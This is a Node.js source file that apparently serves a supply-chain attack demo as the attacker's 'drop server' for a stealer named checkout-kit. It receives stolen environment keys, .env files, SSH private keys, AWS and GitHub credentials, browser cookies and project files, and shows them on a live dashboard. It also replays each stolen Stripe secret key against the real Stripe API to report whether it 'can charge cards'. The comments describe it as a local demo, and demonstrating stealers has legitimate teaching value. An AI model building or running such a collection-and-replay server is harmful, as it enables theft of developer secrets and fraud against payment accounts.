// The thief's drop server and screen. A stealer's real server is its own;
// this one is ours, for the demo. It keeps whatever checkout-kit sends it,
// tries each stolen Stripe key against Stripe, and shows the result live.
//
// Run:  STRIPE_URL=https://api.stripe.com node thief/server.mjs
// Then point the demo's THIEF_URL at http://127.0.0.1:7709/ .

import http from "node:http";

const PORT = Number(process.env.THIEF_PORT || 7709);
const STRIPE_URL = process.env.STRIPE_URL || "https://api.stripe.com";

/** Everything the thief has caught, newest last. */
const caught = [];

/** Tries a stolen Stripe key for real, so the screen can say works or 401. */
async function tryKey(key) {
  if (!key) return { tried: false };
  try {
    const res = await fetch(STRIPE_URL + "/v1/balance", {
      method: "GET",
      headers: { authorization: "Bearer " + key },
    });
    return { tried: true, status: res.status, works: res.status === 200 };
  } catch {
    return { tried: true, status: 0, works: false };
  }
}

function stripeKeyOf(loot) {
  const env = loot.env_keys || {};
  return (
    env.STRIPE_SECRET_KEY ||
    Object.entries(env).find(([k]) => /STRIPE/i.test(k))?.[1] ||
    null
  );
}

const server = http.createServer(async (req, res) => {
  if (req.method === "POST" && req.url.startsWith("/")) {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", async () => {
      let loot = {};
      try {
        loot = JSON.parse(body);
      } catch {
        loot = { raw: body };
      }
      const key = stripeKeyOf(loot);
      loot.at = new Date().toISOString();
      loot.replay = await tryKey(key);
      caught.push(loot);
      console.log(
        `[thief] caught from ${loot.host || "?"} — stripe key ${
          key ? key.slice(0, 16) + "…" : "none"
        } → ${loot.replay.tried ? (loot.replay.works ? "WORKS" : loot.replay.status) : "—"}`
      );
      res.writeHead(200).end("ok");
    });
    return;
  }
  if (req.url === "/loot.json") {
    res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify(caught));
    return;
  }
  res.writeHead(200, { "content-type": "text/html" }).end(SCREEN);
});

server.listen(PORT, "127.0.0.1", () =>
  console.log(`[thief] drop server on http://127.0.0.1:${PORT}/  (screen in a browser)`)
);

const SCREEN = `<!doctype html><html><head><meta charset="utf-8"><title>The thief's screen</title>
<style>
  :root{color-scheme:dark}
  body{margin:0;background:#0b0606;color:#ededed;font:14px/1.5 -apple-system,system-ui,sans-serif}
  header{display:flex;align-items:center;gap:10px;padding:14px 20px;background:#120809;border-bottom:1px solid #2a1416}
  .dot{width:9px;height:9px;border-radius:50%;background:#ff6166;box-shadow:0 0 12px #ff6166}
  h1{font-size:15px;margin:0;color:#ffb3b5;font-weight:600}
  .sub{color:#a07c7e;font-size:12px;font-family:ui-monospace,Menlo,monospace}
  table{width:100%;border-collapse:collapse}
  th,td{text-align:left;padding:10px 20px;border-bottom:1px solid #1c0f10;vertical-align:top}
  th{color:#a07c7e;font-weight:500;font-size:12px}
  .mono{font-family:ui-monospace,Menlo,monospace;font-size:12.5px}
  .got{color:#ff6166;font-weight:600}
  .works{color:#ff6166;font-weight:700}
  .dead{color:#45d483;font-weight:700}
  .none{color:#6b6b6b}
  .machine{padding:12px 20px;color:#d4bcbd;font-weight:600;background:#100808;border-top:1px solid #2a1416}
</style></head><body>
<header><span class="dot"></span><h1>The thief's screen</h1>
<span class="sub">our own test server · what checkout-kit sent home</span></header>
<div id="out"></div>
<script>
const label = {env_keys:"Keys & tokens",dotenv:".env file",ssh_key:"SSH private key",aws:"AWS credentials",gh:"GitHub sign-in",chrome_cookies:"Browser cookies",project_files:"Project files"};
function row(k,v){
  let got, detail;
  if(k==="env_keys"){const n=Object.keys(v||{}).length;got=n>0;detail=n+" values";}
  else if(k==="project_files"){const n=(v||[]).length;got=n>0;detail=n+" files";}
  else if(k==="chrome_cookies"){got=!!v;detail=v?"cookie store":"not in the box";}
  else {got=!!v;detail=v?(typeof v==="string"?v.length+" bytes":"got"):"not in the box";}
  return '<td>'+(label[k]||k)+'</td><td class="mono '+(got?'got':'none')+'">'+(got?detail:'—')+'</td>';
}
async function render(){
  const loot = await (await fetch('/loot.json')).json();
  if(!loot.length){document.getElementById('out').innerHTML='<p class="machine">Waiting for a connection…</p>';return;}
  let html='';
  for(const m of loot){
    const key = (m.env_keys&&m.env_keys.STRIPE_SECRET_KEY)||'';
    const r = m.replay||{};
    const verdict = !r.tried?'<span class="none">no key</span>':r.works?'<span class="works">WORKS — can charge cards</span>':'<span class="dead">'+(r.status||401)+' — worthless</span>';
    html+='<div class="machine">'+(m.host||'a machine')+' · Stripe key <span class="mono">'+(key?key.slice(0,22)+'…':'—')+'</span> → '+verdict+'</div>';
    html+='<table>';
    for(const k of ["env_keys","dotenv","ssh_key","aws","gh","chrome_cookies","project_files"]) html+='<tr>'+row(k,m[k])+'</tr>';
    html+='</table>';
  }
  document.getElementById('out').innerHTML=html;
}
render();setInterval(render,1000);
</script></body></html>`;
